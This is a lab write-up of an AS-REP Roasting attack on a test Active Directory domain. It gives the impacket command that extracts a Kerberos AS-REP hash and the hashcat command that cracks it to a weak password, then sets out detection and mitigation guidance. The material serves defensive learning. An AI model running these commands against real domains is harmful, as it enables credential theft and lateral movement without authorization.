# AS-REP Roasting Attack

This attack is for accounts that have Kerberos pre-authentication disabled. It uses a users.txt list, which for lab purposes only contains the vulnerable user account.

---

&nbsp;

### Getting the hash:

We will use impacket to get the hash and save it to a file for cracking it later.

&nbsp;

```bash
impacket-GetNPUsers corp.local/ -dc-ip 192.168.91.129 -usersfile users.txt -no-pass > as-rep-hash.txt
```

&nbsp;

We successfully retrieved the hash:

$krb5asrep$23$asrep.user@CORP.LOCAL:b6942[redacted]...

![AS-REP-HASH](../screenshots/as-rep-hash.png)

---

&nbsp;

### Cracking the hash

We will use hashcat to crack the password from the hash. The `-m` argument specifies the hash type, which in this case is 18200 for Kerberos 5 AS-REP hashes, which is the format retrieved from accounts with pre-authentication disabled.

&nbsp;

```bash
hashcat -m 18200 as-rep-hash.txt /usr/share/wordlists/rockyou.txt
```

We successfully cracked the password:

$krb5asrep$23$asrep.user@CORP.LOCAL:0d05[redacted]...$: **Password1**
&nbsp;

![AS-REP-HASH-CRACKED](../screenshots/as-rep-hash-cracked.png)

### Results

The password for `asrep.user` was cracked to `**Password1**` (fitting, given the account
was named for the attack it enables). This yields another valid domain credential —
another foothold, and another account to enumerate with for the next stage of the chain.

---

## Detection

**MITRE ATT&CK:** T1558.004 (AS-REP Roasting)

- Event ID 4768 with pre-authentication type 0 (PA-ENC-TIMESTAMP absent) — a Kerberos AS request for an account where pre-auth was disabled.

- The real giveaway is configuration: enumerate accounts with "Do not require Kerberos preauthentication" enabled — in a healthy domain that list should be empty, and any account on it is a standing roasting target.

- Caveat: AS-REP requests are comparatively rare in normal traffic, which makes volume anomalies easier to spot than with Kerberoasting.

## Mitigation

- Never disable Kerberos pre-authentication; audit for and remediate any account with it disabled (PowerShell: Get-ADUser -Filter "PreAuthNotRequired" -Properties ...)

- Where pre-auth must be disabled for legacy reasons: 25+ character random passwords, since the AS-REP is crackable offline.

- Enforce AES-only Kerberos where possible — raises offline cracking cost the same way it does for Kerberoasting.